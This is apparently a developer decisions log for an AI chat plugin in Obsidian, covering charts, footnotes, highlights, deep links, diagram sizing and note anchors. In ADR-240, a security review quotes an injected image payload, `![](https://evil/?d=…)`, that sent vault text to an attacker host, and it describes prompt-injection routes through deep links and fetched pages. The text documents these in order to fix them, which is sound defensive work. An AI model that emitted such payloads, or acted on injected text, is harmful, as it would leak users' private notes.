- **Worth drawing, at the tool door.** `chartWorthDrawing(spec)` in `services/chartSpec.ts` answers "should it be drawn" after `parseChartSpec` has answered "can it". `acceptChartCall` refuses a new chart with fewer than 3 values; a bar chart whose values take fewer than 3 different values (it shows only "same" and "different"); a line or pie that is all one value; a one-series bar chart with a missing value (the empty slot reads as zero); a bar chart where a non-zero bar is under 2% of the tallest (`MIN_BAR_SHARE`): a sliver, and values that far apart are usually different measures that do not belong on one axis (a second chart, *The context-switching cascade*, put 1,200 switches a day beside 10 spheres, 8 tabs and 4 desktops). Each refusal is `Error: not drawn. …`, naming what it saw and telling the model to write a sentence or a short table, and never to write the chart as a block. A chart call draws no chip, so the refusal is not shown to the user; the model answers in text instead.
- **Not at the render door.** Charts already in notes and conversations render as before: a rule about taste must not turn yesterday's chart into an error card. The standing prompt (`CHART_WHEN_INSTRUCTION`) states the same rule for the block path.

- **One measure per axis, in the prompt.** Whether values share a unit cannot be read off the numbers, so `CHART_WHEN_INSTRUCTION` says it: only values of the same measure and unit on one axis; different metrics are a list of facts.
- **Every bar keeps a name** (closes D-66). A category label that does not fit its slot is shortened with an ellipsis (`fitLabel`, `slotChars`), its full name kept as the SVG `<title>` for a hover. Labels are thinned only when a slot cannot hold `MIN_LABEL_CHARS` (6) characters — many categories, where a name per bar was never possible.

**Not done.** A block the model writes itself is not checked (D-65).

**Guards.** `tests/ToolHandler.test.ts` (`chartWorthDrawing`: both charts that prompted this, slivers measured against the tallest bar ignoring zero and sign, too few values, a flat line and pie, an empty bar named, a line gap and a grouped bar still drawn; the door says "not drawn" and adds nothing; an old two-point chart still parses) · `tests/chartCard.test.ts` (the title appears once) · `tests/chartLayout.test.ts` (no title and no room for one when left out; four long category names all drawn, shortened, whole in `full`; forty still thinned). The fixtures of three tests moved from two points to three, the least a new chart is drawn for.

**Addendum (2026-09-27) — D-65 closed: a chart the model writes itself is checked at commit.** `commitAnswerCharts` is now the ONE commit step for the send and for a model comparison: it splices the tool's charts in (`spliceChartBlocks`) and then runs `demoteUnworthyCharts`, which holds every ```pythia-chart block the model wrote itself to `chartWorthDrawing`. A refused block becomes the table of its data (`chartAsTable`): the title as a bold line, one row per category, one column per series with the unit in its header, a gap as "–", the note and the series' sources under it — nothing lost, and no word added in any language, since the answer's language is the model's. A table is what the tool door tells the model to write instead, so the two paths now end the same way. It runs once, on the answer being committed, **never on a stored message**: the render door still draws what is already there. A block that does not parse is left for the card to explain. Guards: `tests/chartCommit.test.ts`.

## ADR-237 — The files Pythia's engine left behind are removed

**Status:** Active · 2026-09-27

**Context.** ADR-224 deleted the engine but not what it had written. The plugin folder still holds `vault-embeddings-<family>.bin` and `related-embeddings-<family>.bin` (tens of megabytes on a large vault), their `.journal.bin` files and `embedding-worker-<version>-<hash>.mjs`, and a synced vault carries them to every device. The one reader left was Schreibstube's one-time import of Pythia's index, and Schreibstube's move to transformers 4 (its PR #206) marks every row with the runtime generation that embedded it and rejects unmarked rows. Pythia's files predate the mark and nothing here will ever write it, so an import now copies the files only for every row to be embedded again.

**Decision.** At layout-ready, `removeLeftoverEngineFiles` (`services/leftoverEngineFiles.ts`) lists the plugin folder and removes the files `isLeftoverEngineFile` matches: those two index names with a `.bin` or `.journal.bin` ending, and the Worker bundle, directly in the folder only. Anything else, in a subfolder or by any other name, is left. A file that cannot be removed is named in the debug log and tried again at the next start. It runs off the startup path; nothing waits for it.

**Not done.** The model download is left alone. transformers.js kept it in the browser's Cache Storage, which every plugin on the origin shares, and Schreibstube reads the same model from it. A device still on a Pythia from before ADR-224 writes its files again, and a current one removes them again, until both are updated. That costs disk writes and nothing else.

**Guards.** `tests/leftoverEngineFiles.test.ts`: both indexes, their journals and the Worker bundle match; `data.json`, `main.js`, `manifest.json`, `styles.css` and `secrets.json` do not, nor a file in a subfolder, in another plugin's folder or under a look-alike name; removal keeps the rest, names a file it could not remove and carries on, and is silent when there is nothing to do.

---

## ADR-238 — A note Pythia writes cites its sources as footnotes

**Status:** Active · 2026-09-27

**Context.** In the chat, a statement drawn from a vault note or a Tavily result carries a `⟦cite:…⟧` marker, painted as a numbered chip, and the sources row lists what each number points at. A note written by `create_note`, `rewrite_note` or `prepend_note` had neither. The note tools never mentioned citing, so a model either left the markers in the content — literal `⟦cite:web:3⟧` in the vault, pointing at nothing a reader could follow — or dropped the sources, and the note read as the author's own knowledge. The web results that could have named the pages were in `ToolCallController`, one step from the write and never handed to it.

**Decision.** A note write turns every citation marker into a Markdown footnote, in `citationsToFootnotes` (`services/noteFootnotes.ts`, pure):
- `⟦cite:note:<path>⟧` becomes `[^n]` with `[^n]: [[Folder/Note|Note]]` — `noteWikilink`, the one link builder, so it resolves to THIS note when two share a name.
- `⟦cite:web:<n>⟧` becomes `[^n]` with `[^n]: [Title](url)`, resolved against the results this answer fetched by the chat's own rule (number, then domain — ADR-226). `ToolHandler.execute` takes them as a fifth argument; `ToolCallController.runWrite` passes its `webSources`. A marker nothing fetched answers for is dropped with no footnote, as its chip is in the chat.
- Numbered by first appearance, one footnote per source. A number already used as a label in the content, or in the note a `prepend_note` joins (`NoteWriter.prependWithSeparator`'s new `prepare` sees the current text), is skipped, so Pythia's footnotes never collide with the author's. A marker inside a fenced code block is text and stays. Foreign `【…†…】` noise is removed.
- The three note tools tell the model to cite with the same markers and not to write footnotes or a sources list of its own (`NOTE_CITATION_INSTRUCTION`): one way to cite, and Pythia owns the numbering, as in the chat.

**Transcripts too** (same day, asked for by the user). *Save to note* (`appendConversationSlice`) and the archive (`archiveNoteContent`) footnoted the markers away with `stripCitationMarkers`; the archive most of all needs them, because the conversation it saves is about to be deleted and the note is where its sources survive. Both now use `FootnoteNumbering`: one numbering per note, built over every message and (Save to note) the note being appended to, and each message's markers resolved against its OWN stored `sources` (`messageSourcesResolver`, found by what the marker said, as the chip is — ADR-226; a pre-ADR-226 bare-domain source is linked as https). A source cited in two messages keeps its first number and is defined once, under the message that cited it first. `stripCitationMarkers` had no caller left and is removed. The chat answer itself is unchanged.

**Guards.** `tests/noteFootnotes.test.ts`: a vault and a web marker become footnotes; a domain marker resolves to its first result; an unresolved web marker, or any web marker with no results, leaves no footnote; two markers for one source share one; a title's brackets and a URL's spaces and parentheses cannot break the link; a label in the content or the existing note is never reused; a fenced marker is left alone; a message's markers resolve against its own sources, a legacy domain source links as https, a numbering shared across messages defines a source once. `tests/conversationArchive.test.ts` and `tests/NoteWriter.test.ts`: the archive and Save to note write footnotes, numbered around the note's labels. Through `ToolHandler`: `create_note` and `rewrite_note` write the footnoted content, `prepend_note` numbers around the note's labels, and every note tool's description carries the marker instruction.

---

## ADR-239 — A favorite is a highlight in the note it is written to

**Status:** Active · 2026-09-27

**Context.** A favorite marks a passage of an answer the user wanted to keep (ADR-085), painted yellow in the panel. Once the passage left the panel it lost the mark: *Save to note*, the archive, and a note the model wrote with the passage in it all carried the text, but nothing said which part the user had starred. The note is where the conversation lives on after the archive deletes it, so a mark that does not reach the note does not last.

**Decision.** Every note Pythia writes wraps a favorited passage in Obsidian's Markdown highlight `==…==`, through one pure module, `services/favoriteHighlights.ts`.
- **Found by what the user saw.** A favorite stores the *rendered* text and its occurrence (ADR-085), not a source offset. The Markdown source is projected unit by unit onto what it renders to — `**bold**` shows "bold", `[text](url)` "text", `[[Folder/Note|Note]]` "Note", a citation marker its chip's number (`messageCiteText`, the chip's own lookup), a list or heading marker nothing — and the favorite is found in that projection, whitespace ignored.
- **Nested properly, or not at all.** A covered run whose markup is balanced is wrapped whole (`==a **b** c==`), widened to the delimiters touching its edges when that balances it (a passage starting at a link's text). Otherwise it is wrapped piece by piece around the plain text between the markup (`**b==old==** ==claim==`), so it never produces `**b==old** claim==`, which Obsidian renders as neither. A code span and a wikilink are atomic and wrapped whole, because `==` inside them would be literal. A fenced block, a table-cell boundary and an existing highlight are never crossed or doubled, and a highlight never crosses a line.
- **Three doors.** *Save to note* (`appendConversationSlice` takes the conversation's favorites) and the archive (`archiveNoteContent`) highlight each message's own favorites before its citations become footnotes (ADR-238). A note tool (`create_note` · `rewrite_note` · `prepend_note`) highlights where its content repeats a favorite: `favoritePassages` finds each favorite in its own message and keeps the text without the chip numbers, since the model's markers in the new note are numbered differently. `ToolHandler.execute`'s fifth argument became `{ webSources, favorites }`.

**Not done.** A favorite that cannot be found (its message changed, a legacy favorite with no text, or a selection over several blocks that `findRange` could not repaint either, D-23) is skipped without a word: the note is written, and the missing mark is visible in the note itself. The chat, the navigator and *Save to inbox* are unchanged. See D-67.

**Guards.** `tests/favoriteHighlights.test.ts`: plain, bold, link, partial-bold, occurrence, whitespace, list prefix, wikilink and code span atomic, fenced block untouched, no doubled highlight, no crossing table cells, overlapping favorites merged, a missing one skipped, chip numbers read and kept outside the highlight, and a favorite found in text the model writes with other citation numbers. `tests/conversationArchive.test.ts`, `tests/NoteWriter.test.ts` and `tests/noteFootnotes.test.ts` cover the three doors.

---

## ADR-240 — Third whole-codebase review: time, lifetime and authority

**Status:** Active · 2026-09-28

**Context.** A senior-engineer review of the whole codebase (six parallel reviewers: security, providers, persistence, core UI, remaining UI, tooling) found 75 defects, all fixed in the same change and listed in `docs/engineering-review.md` under *Review — 2026-09-28*. Principles 1–6 (ADR-159/161) held up: most findings were not violations of them. Three shapes were new, and each accounted for a cluster.

1. **State read before an await and written after it** (13 findings). `applyCap` returned a list computed before its archive writes and assigned it over the live one (a conversation created meanwhile vanished); a dirty mark set during an in-flight write was cleared by it (the newest turn lost on quit); two full renders interleaved into one list; a late "by meaning" result landed in the related list; the auto title overwrote a rename made while it generated; a summary was written to a conversation object a reload had replaced; Resume set its mode before the summary call that could fail.
2. **Something started that nothing ends** (11 findings). Stop was not recognised as an abort (the SDKs' `APIUserAbortError` has `name === "Error"`), so it was retried and reported as a network error; Stop could not end a pending write confirmation, and a later click still wrote the note; render children accumulated on the view for its whole life; document listeners, a ResizeObserver and a pin body outlived the leaf; a meaning-search timer fired after the panel closed.
3. **Untrusted text given the user's authority** (6 findings). Rendered answers fetched remote images at once, so an injected `![](https://evil/?d=…)` exfiltrated vault text without a click or a tool call; a deep link auto-sent its text as the user's message, which armed search and admitted its links to `read_url`; `create_note` could write a prompt template; every link printed in a fetched page became readable.

**Decision.** Three principles join the canonical list in `CLAUDE.md`:

7. **An await is a boundary in time.** After an `await`, re-read what you are about to write — by id from the store, not the captured object — and confirm the world you started in still holds (a generation counter, a name still equal to what you asked about, a mark unchanged). Never write back a value computed before the await.
8. **Everything started has an owner that ends it.** A request, a pending promise, a listener, an observer, a render child or a timer is tied to an owner — the abort signal, a `Component`/`RenderSlot`, the view's `onClose`, the plugin's unload — that ends it. Stop and close must reach every pending thing, including one waiting for the user.
9. **Model and web output carry no authority.** Text from a model, a fetched page or a link from outside is data: it can never authorize an action, widen what may be read, fetch from the network, or become a standing instruction, without a gesture from the user.

Notable decisions inside the fixes:
- **Remote media load on demand** (`ui/remoteMedia.ts`): the markdown is rewritten before rendering (a browser starts fetching when an `<img>` gets its `src`, before any DOM pass could see it), then placeholders naming the host load it on a press. `renderAnswerMarkdown` is the one entry point; a test fails on another `MarkdownRenderer.render` call site under `ui/`.
- **`cmd=inject` prefills, never sends.** The link can come from any page; the user reads the text and presses Send.
- **A tool never writes a template** (`declaresPythiaTemplate`), and the confirm chip shows the whole path.
- **`read_url` admits only the addresses a tool returned** (`WebReadScope.addResults`), never links inside a page.
- **No backwards compatibility** (the product has no outside users): the settings migrations of 1.x–2.x and the Electron `safeStorage` key decryption are removed; an old key is dropped by `mergeSettings` like any unknown key.
- **Numbers are range-checked at the boundary**: `NUMBER_SETTING_BOUNDS` in `models/settings.ts` is the one table; `mergeSettings` and the conversation overrides fall back to the default (principle 6: to *inherit*) outside it.
- **`minAppVersion` is 1.11.4**, the version `secretStorage` needs; it was 1.4.0 since 1.0.0. The next release's `versions.json` row carries it.

**Not done.** The provider instances are shared by every open view, so a send in one leaf aborts another's stream (D-68). Notes Pythia writes still carry remote-image syntax, which Obsidian's own reading view fetches (D-69).

**Guards.** Principle 7: `tests/ConversationStore.test.ts` (a re-marked id survives), `tests/viewFixes.test.ts` (a render abandoned mid-switch). Principle 8: `tests/retry.test.ts` and `tests/BaseProvider.test.ts` with the SDKs' real abort classes, `tests/toolCallNoteWrites.test.ts` (Stop declines a pending confirm). Principle 9: `tests/remoteMedia.test.ts` (no remote `src` survives; no other render entry point), `tests/declaresPythiaTemplate.test.ts`, `tests/webReadScope.test.ts` (a link inside a result is refused). Tooling: `noImplicitOverride`, `isolatedModules`, `allowUnreachableCode: false` and `lint --max-warnings 0`; the release workflow runs the four CI steps.

---

## ADR-241 — The shortcut link: open Pythia, or start a conversation, from outside Obsidian

**Status:** Active · 2026-09-28

**Context.** The user wants a macOS / iOS Shortcut that starts Pythia: by default it opens the panel, with one parameter it starts a new conversation. `obsidian://pythia` already did both (`cmd=new`), but three things were missing: a link fired while Obsidian was closed acted before the workspace existed; `text` had no length check and invisible characters passed through to the composer; and the user had to assemble the link by hand, vault name included.

**Decision.**
- **One link, one switch.** `obsidian://pythia?vault=<name>` opens; adding `&new=true` starts a conversation. The flag counts by presence (Obsidian may deliver a bare `&new` as `""` or `"true"`); `0`/`false`/`no` is the explicit "just open"; an explicit `cmd` wins. `cmd=new` stays.
- **The link keeps the plugin's name.** Obsidian's link actions are one namespace across all plugins; `pythia` is already Pythia's own, so no second action (`pythia-new-conversation`) was registered — two names for one handler is two things to document.
- **`text` is untrusted.** Any page can open an `obsidian://` link. `linkText` is the one check: control, zero-width and bidi characters removed (they would hide text from the reader before Send), trimmed, and at most `MAX_LINK_TEXT_CHARS` = 4000 — **refused whole with a Notice**, never cut, because a truncated prompt is a different prompt. It applies to `inject` as well. With `new`, the text is **prefilled, never sent** (ADR-240's rule for `inject`): nothing that costs money or sends data starts until the user presses Send.
- **Wait for the workspace.** `DeepLinkHost.ready()` (`workspace.onLayoutReady`) is awaited before any action — after the text check, so a refused link opens nothing.
- **Copy, not type.** A new settings section, **Links and shortcuts** (`ui/settings/links.ts`), just before Troubleshooting, shows three links with the current vault name (read at render time, never stored) — open, new conversation, and *ask*, which ends in `&text=` so a Shortcut appends its URL-encoded input — each with a labelled **Copy link** button (`copyTextFromLabel`, `ui/clipboard.ts`; an icon-only button was easy to miss). No existing section's remit covered "how to reach the plugin from outside", which ADR-209 says is the finding, not a reason to squeeze it into Troubleshooting.

**Guards.** `tests/deepLink.test.ts` (the flag's forms, `ready()` gating, the limit refused before anything opens, invisible characters stripped, `pythiaLink`), `tests/settingsIA.test.ts` (section order and remit).

---

## ADR-242 — A diagram is sized where Obsidian actually draws it

**Status:** Active · 2026-09-28

**Context.** A wide Mermaid flowchart in an answer was shrunk to the chat's width: labels a third of their size, nothing to scroll. ADR-004's treatment (natural size from the viewBox, a scroll frame, drag-to-pan) never ran on it. Read out of the installed Obsidian 1.13.7 (`app.js`): the Mermaid post-processor finds `code.language-mermaid`, renders asynchronously and **replaces the `<pre>`** with `<div class="mermaid"><svg width="100%" style="max-width: …">`. There is no `block-language-mermaid` container — only a plugin's `registerMarkdownCodeBlockProcessor` makes one — and no source left in the DOM. Every Pythia selector and test fixture described a DOM Obsidian does not produce. When the decorator ran before the swap, the `<pre>` was framed as a code block and the diagram then landed inside a "mermaid" code frame. Separately, a Vizardry canvas *is* a `block-language-vizardry` element; the generic treatment made its root the scroll container, forced `width: auto` on every SVG in it, and `stampSvgSize` sized the first SVG it found — a 16px toolbar icon, stamped to 24px — while the drawing itself was untouched.

**Decision.**
- **`div.mermaid` is a diagram**, beside `[class*='block-language-']`, in `ui/CodeBlockDecorator.ts` and in `styles.css`.
- **A pending Mermaid `<pre>` is not framed as code**, and the container is watched (`watchPendingMermaid`) until no pending block is left; each swap is decorated as it lands. No timeout: Obsidian draws a block in a hidden pane only when it is shown. The observer ends when the last block is drawn, and otherwise goes with the subtree it observes. A block behind Obsidian's untrusted-vault guard (`.mermaid-wrapper`) is left as Obsidian drew it and does not keep the watch alive.
- **The diagram's own SVG** (`diagramSvg`) is the first SVG outside a button that is not an `.svg-icon`.
- **A canvas that lays itself out is left alone** (`SELF_SIZED = ".vizardry-canvas"`, and `:not(.vizardry-canvas)` in every diagram rule). Vizardry sizes its SVGs to the host and scrolls them in its own frames; its readability floor lives in Vizardry (Vizardry DECISIONS, 2026-09-28: no SVG canvas below 90% of its designed size).
- **No Copy or Pin on a Mermaid diagram yet.** The source is gone from the DOM once Obsidian swaps it in, so `diagramSource` finds nothing and no button is drawn, as before. Recovering it from the message's Markdown (the n-th fence ↔ the n-th `div.mermaid`) is D-70.

**Verified** in a Chromium harness with Pythia's stylesheet and decorator, Vizardry's real renderer and Mermaid 11 swapped in the way Obsidian 1.13.7 does it, at 400px and 640px: the reported flowchart draws at scale 1.0 (16px labels) and scrolls; every Vizardry SVG keeps its smallest label at 9px or more and scrolls in its own frame.

**Guards.** `tests/diagramDecorator.test.ts` — Obsidian's real Mermaid markup is sized, a pending block is not framed and is sized on swap, the guard is left alone, a Vizardry canvas gets no stamp and no diagram rule, and an icon ahead of the drawing is never the SVG sized. All six fail against the previous decorator.

## ADR-243 — A diagram fills the column and shrinks to a floor, instead of being pinned to its natural size

**Context.** ADR-242 fixed Mermaid being shrunk to unreadable by pinning the drawing's `width` and `height` to its `viewBox`. In a narrow sidebar that trades one problem for another: measured in Chromium with Mermaid 11 in a 376px column, a flowchart drew at 1051 × 770 px and a sequence diagram at 893 × 363 px. Mermaid lays out sparsely, so at 1:1 most of what is visible is the gap between nodes, the block is tall, and the reader sees the left third. The report was "too much whitespace" after 3.6.1.

**Decision.**
- **`stampSvgSize` states a fact, CSS decides the layout.** The decorator stamps only the natural width as `--p-diag-w` (and adds `p-diag-svg`; a missing `viewBox` is synthesised from a known width and height). It pins no width or height.
- **The rule is Vizardry's SVG rule** (`.vzd-wardley-svg`, `.vzd-cmap-svg`): `width: 100%; min-width: calc(var(--p-diag-w) * var(--p-diag-floor)); max-width: var(--p-diag-w); height: auto; margin: 0 auto`. It fills the column, shrinks to a floor, scrolls in the existing frame below it, is never enlarged past its natural size, and its height follows the aspect ratio.
- **`--p-diag-floor` is 0.625**, set on `.p-ai-body`: Mermaid's 16px labels read at about 10px, the size Vizardry accepts at its own floor. It is a custom property so a CSS snippet can tune it without a release. Measured at 376px: floor 1.0 → 770px tall, 0.75 → 577, **0.625 → 481**, 0.5 → 385 (labels ~8px).
- **A drawing whose height is unknown** (no `viewBox`, a width only) keeps the old pinned pixel size: with no aspect ratio, `height:auto` would collapse it.
- A Vizardry canvas is still left alone (ADR-242); this changes only what Pythia does to Mermaid, PlantUML and other `block-language-*` SVGs.

**Not verified.** Obsidian itself and iOS WebKit (`height:auto` on an SVG with a `viewBox`); the harness was Chromium. Whether 0.625 is the right floor for real answers is a judgement to tune with the property.

**Guards.** `tests/diagramDecorator.test.ts` — the drawn and swapped-in Mermaid get `--p-diag-w` and `p-diag-svg` and no pinned height; an icon ahead of the drawing is never the one sized.

## ADR-244 — Readability before fit: the diagram floor is Vizardry's 0.9

**Context.** ADR-243 set `--p-diag-floor` to 0.625 so a wide Mermaid diagram scrolled less, at the cost of 16px labels shrinking to about 10px. The user's stated priority is the other way round: sideways scrolling is fine, readability comes first.

**Decision.** `--p-diag-floor` is **0.9** — the floor Vizardry's SVG canvases already use (`min-width` = 90% of the design width), so Mermaid, PlantUML and Vizardry share one rule and labels stay at about 14px. A diagram wider than that scrolls in its frame. Measured at 376px with Mermaid 11: the reported flowchart draws at 946 × 693 (was 657 × 481 at 0.625).

**Consequence.** Whitespace from Mermaid's sparse layout is not a sizing problem and is no longer traded against legibility; making a diagram more compact belongs to Mermaid's own spacing (`nodeSpacing`, `rankSpacing`), explored separately.

**Guards.** `tests/diagramDecorator.test.ts` fails if the floor drops below 0.9.

## ADR-245 — A Mermaid diagram is laid out compactly, not drawn smaller

**Context.** With readability first (ADR-244), a diagram is not shrunk to fit, so the whitespace in a sidebar comes from Mermaid's own layout: 50px between nodes and between ranks. Scaling cannot remove it without shrinking the text.

**Decision.**
- `compactMermaid` (`ui/mermaidSpacing.ts`) puts one `%%{init}%%` line at the top of every ```` ```mermaid ```` / `~~~mermaid` block: flowchart `nodeSpacing 30 · rankSpacing 35 · padding 8`, sequence `actorMargin 20 · messageMargin 20 · boxMargin 5 · diagramMargin 10/5`.
- **Measured** with Mermaid 11: the reported flowchart 1051 × 770 → **783 × 611**; a four-participant sequence diagram 878 × 363 → **708 × 323**. Labels unchanged, no overlaps. A tighter setting (20/25) reached 685 × 537 but crowds edge labels, so the moderate one ships.
- **Display only.** Applied inside `renderAnswerMarkdown` on the way into the renderer, never to `Message.content`: Copy, Save to note and the archive keep the source as the model wrote it, so a diagram in a vault note draws with Obsidian's default spacing.
- **The author wins.** A block whose first line is `%%{` or frontmatter `---` is left alone.
- An `init` directive rather than frontmatter `config:` because it works across the Mermaid versions Obsidian has shipped.

**Not verified.** Inside Obsidian (that its Mermaid honours the directive); measured in a Chromium harness with Mermaid 11.

**Guards.** `tests/mermaidSpacing.test.ts`: the line is added, a configured block and other fences are untouched.

## ADR-246 — The Ablage: text held until the user picks where it goes

**Context.** Getting text from an answer into a note meant choosing the place first: *Insert into note* writes at the last cursor at once, the note tools write a note the model names. The user asked for the other order — put the text aside, then insert it "at the time of execution", where they are standing. The system clipboard does not serve: the next copy overwrites it, it cannot carry the answer's web sources, and iOS guards it.

**Decision.**
- **One slot** (`services/ablage.ts`), kept in `data.json` beside the rename log. **A new item replaces the last, and inserting empties it** — both the user's decisions; a history was offered and declined (D-71).
- **Filled two ways.** The chat's selection toolbar gets **Add to Ablage** (the deferred twin of *Insert into note*: same text, same conversation backlink). And a new `write_mode: stage` gives the model `stage_text`; `all` offers it beside the three note tools. `WRITE_MODES` / `WriteMode` in `models/types.ts` is now the one list — it had five hand-written copies.
- **No confirmation card for `stage_text`.** It writes nothing to the vault; the user's insert, later, is the gesture (principle 9: the model may fill the Ablage, never insert from it). A template declaration is refused, as for a note.
- **Emptied from the editor**: Obsidian's context menu shows *Insert from Ablage: <first line>* whenever it holds an item, and the `insert-from-ablage` command serves a hotkey and a phone. The text replaces the selection or goes in at the cursor as **one** `replaceSelection` — one undo step.
- **The item the user saw, or nothing.** The menu captures the item's `createdAt`; if another put or an insert elsewhere changed it before the click, nothing is inserted and a Notice says so. The text goes in first, synchronously, and the slot is emptied after (principle 7).
- **Citations travel.** `stage_text` keeps the answer's fetched web results with the text; at insert, `citationsToFootnotes` numbers the footnotes around the target note's own labels (ADR-238), so an insert never collides with a `[^1]` already there.
- **Sync.** The slot carries `updatedAt` even when empty, and a load keeps the newer write (`mergeAblage`, a tie keeps memory, ADR-133) — an insert on one device is not undone by a stale copy from another.
- **Limits** are a pin's: 20 000 characters, refused with a Notice, never truncated. An empty text is refused too.

**Guards.** `tests/ablage.test.ts` (one slot, replace, refusals, take-only-what-was-shown, the data.json boundary, http-only sources, the merge); `tests/ablageInsert.test.ts` (one edit, stale menu inserts nothing, footnotes numbered around the note's); `tests/ToolHandler.test.ts` (`stage` offers only `stage_text`; `all` includes it).

## ADR-247 — Rewrite presets on a selection in a note

**Context.** Rewriting a passage (ADR-178) always meant: select, *Rewrite selection with Pythia*, go to the sidebar, type the instruction. The common instructions are the same few every time.

**Decision.**
- A second entry beside it, **Rewrite with Pythia as…** (context menu and the `rewrite-selection-as` command), opens `RewritePresetModal`: four built-in presets (shorter · clearer · more formal · in English, `ui/rewritePresets.ts`, instructions in the UI's language), every template with `rewrite_preset: true`, and *Own instruction…* — which is the ADR-178 arm, unchanged.
- **A preset arms and sends at once.** A template preset rides as a one-send layer (ADR-177); its `auto_prompt` is the instruction, else "Rewrite the passage below". With no conversation open, one is created — a preset has nothing to discuss first.
- **The answer is still a proposal** (user decision): *Replace in note* stays its own press, verified exactly and applied as one undo step. A preset saves typing, never the look before the write.

**Guards.** The ADR-178 rules and tests are unchanged and cover the apply; `tests/uiArchitectureDoc.test.ts` names the new modal.

### Addendum — review of #269 (2026-09-29)

- **A rewrite target's text and range are read in one place** (`captureTarget`), and the context menu captures it as it opens. The preset picker read the text before the modal and the range after it; a modal that collapsed the selection (a phone) produced a target that Replace in note refused as stale.
- **A preset never touches the user's draft and never arms a send that cannot happen.** It is refused while the view streams, optimizes or holds a comparison (`view.sendBlocked`), and sends with `sendText`, which restores the composer. `arm(target, { sending: true })` skips the "say what to change" Notice and the focus; the header repaints for a template preset.
- **`stage_text` honours Stop**: an aborted signal puts nothing in the Ablage (principle 8).
- **A tool offered is never refused.** `ToolCallController.handler` takes the write mode the tools were offered with — the send's `turnConv`, a template armed for one answer included — and every allow-check reads it. The note tools had the same mismatch.
- **A model-written item says so** (`byModel`): the menu reads *Insert from Ablage (written by Pythia): …*, so the model's text, which may replace the user's own item, is never mistaken for it (principle 9).
- The size limit in the Notice comes from `ABLAGE_MAX_CHARS`.
- **Not changed, deliberately:** a failed `data.json` write already raises its own Notice (the put still holds in memory); a stage-only turn with no words is still dropped (the Notice says the item is there); and each put/take writes the whole file, as every other state change does — a separate store is not worth it for one item.

**Guards.** `tests/toolCallStage.test.ts`: the item is the model's; a Stop stores nothing; the offered write mode decides; `byModel` is validated.

## ADR-248 — A diagram's left edge is always reachable, and its floor is a label size

**Context.** After 3.7.0 a wide Mermaid diagram in an answer showed its middle, with the left part cut off and no way to scroll to it. The Klartext theme's *center diagrams* setting makes `.mermaid` `display: flex; justify-content: center` at (0,2,1), which outranked Pythia's (0,2,0) rules. A centred flex item wider than its scroller overflows to the left as well as the right, and a scroller never reaches negative overflow. Measured in Chromium with Mermaid 11 and Klartext's rules at a 376px column: the drawing started **214px left of the box**; scroll width 590 for an 803px drawing. The user also asked for the diagram to be a little smaller.

**Decision.**
- **The container is a block**, at (0,3,0) — `.pythia-view .p-ai-body :is(.mermaid, …) { display: block }`. The svg's own auto margins still centre a drawing that fits; one that does not starts at the left edge and scrolls. Measured after: left edge 0, scroll width = drawing width.
- **The floor is a label size, not a share** (revising ADR-244's fixed 0.9). `labelFloor` reads the drawing's smallest label's computed font size and sets `--p-diag-floor` on that svg so it never renders below **11px** (`MIN_DIAGRAM_LABEL_PX`, Pythia's `--font-smaller`), and never above 1. A theme decides the label size — Klartext draws them at 0.9 of the body font (14.4px) — so a fixed share was too large there and would be too small elsewhere. Measured: the reported diagram 803 → **682px** wide, smallest label exactly 11px.
- **0.9 stays as the stylesheet fallback** for a drawing whose labels cannot be measured (no label text, or not yet laid out).

**Guards.** `tests/diagramDecorator.test.ts`: the floor follows the smallest label, never enlarges, falls back to ≥ 0.9; the block rule outranks the theme's flex rule.

## ADR-249 — Note anchors: a passage in a note linked to a chapter, with its summary as a footnote

**Context.** Forks carry a passage *out* of a conversation; nothing carried a passage in a *note* into one. The user asked for the reverse of a fork on Markdown documents: select text in a note, start a conversation, and leave the text marked like a fork origin — accent ink, not the favorite's yellow — with the conversation's summary on hover. One note should link to many conversations, and to **chapters** of them, not only to their start. Two further asks came out of the discussion: a printed note must not lose what the link knew (so the summary becomes a footnote), and a print or export plugin — Schreibstube's print preview first — must be able to ask Pythia to refresh the summaries and add them to the printout.

**Decision.** Settled with the user over five rounds (2026-09-29); the confirmed table is recorded here as the decision.

*The anchor.*
- **Name:** *note anchor* (DE *Notizanker*). "Link"/*Verknüpfung* is the merge link's word (ADR-130).
- **Recognised by its address, never by its markup.** Any `obsidian://pythia?…cmd=resume&id=…[&msg=…]` Markdown link in a note is an anchor — one Pythia wrapped, a copied chapter link pasted by hand, and the older `[↗ Name](…)` backlinks that *Insert into note* and *Save to inbox* write. Pythia writes `==[text](link)==`: the `==` is the fallback for a reader without Pythia and for print; with Pythia the yellow gives way to the fork origin's accent ink (`styles.css`, "Note anchors"), in Reading view (a Markdown post-processor) and in Live Preview and source mode (a CodeMirror `MatchDecorator`).
- **Chapter links.** `resumeDeepLink(id, vault, messageId?)` — still the one builder — adds `msg=`. The target is the **user message** that opens a chapter: its id survives a retry and comparison tabs (ADR-225), and a chapter is the question plus its answer. The deep link opens the conversation at that message; a chapter that is gone still opens the conversation and **says so** (`ResumeResult` in `services/deepLink.ts`, `plugin.openConversationAt`).
- **Every chapter can be copied**: a link icon in the label above each user message (`.p-chapter-link`, on hover where there is hover) and on each row of the `#` navigator's chapter list (`.p-nav-copy`). The copy also sits in `noteAnchors.copied` for **Link selection to …** (command and editor menu), which wraps a selection in it.
- **Start a linked conversation from selection** (command and editor menu) creates the conversation, checks the range still holds the selected text (principle 7 — creating is an await), writes the anchor to the *conversation*, and sends the selection. A changed note gets no write and a Notice; the conversation still starts.
- **Only an inline selection within one line** becomes an anchor (`selectionProblem`): no line break, no link, code, highlight, footnote, table pipe, block marker or half an emphasis. Refused with the reason, never repaired.
- **Every write into the note goes through the editor**, after an exact check, as one undo step (ADR-178's rule).

*The records.* `Conversation.noteAnchors` (`{ path, messageId?, createdAt }`) says which notes link where. It is written when Pythia writes an anchor, and **reconciled** whenever Pythia reads a note — on `file-open`, on the footnote command, and when a print caller names the note — so a pasted link is known and a deleted one is forgotten. It is a vault path, so it follows renames (`renameVaultPaths`; `tests/pathFields.test.ts` classifies it). **A conversation a note links to is never evicted** by the history limit (`partitionEvictions`), and the confirm dialog says so.

*The summary.* A chapter's summary is `Message.chapterSummary` on its user message — `{ text, fingerprint, language?, createdAt }`, a **snapshot** like `Message.cost`. `chapterFingerprint` hashes the question and the kept answer, so a retry or a kept comparison makes it **outdated** rather than wrong. It is one utility call on the fast model (`generateChapterSummary`, `chapterSummaryPrompt`: one or two sentences, substance not session, ADR-141's rule shortened), routed through `languageLabel` (ADR-148). An empty reply is a failure, never an empty summary (ADR-158). A link to a whole conversation uses the conversation summary's first two sentences.
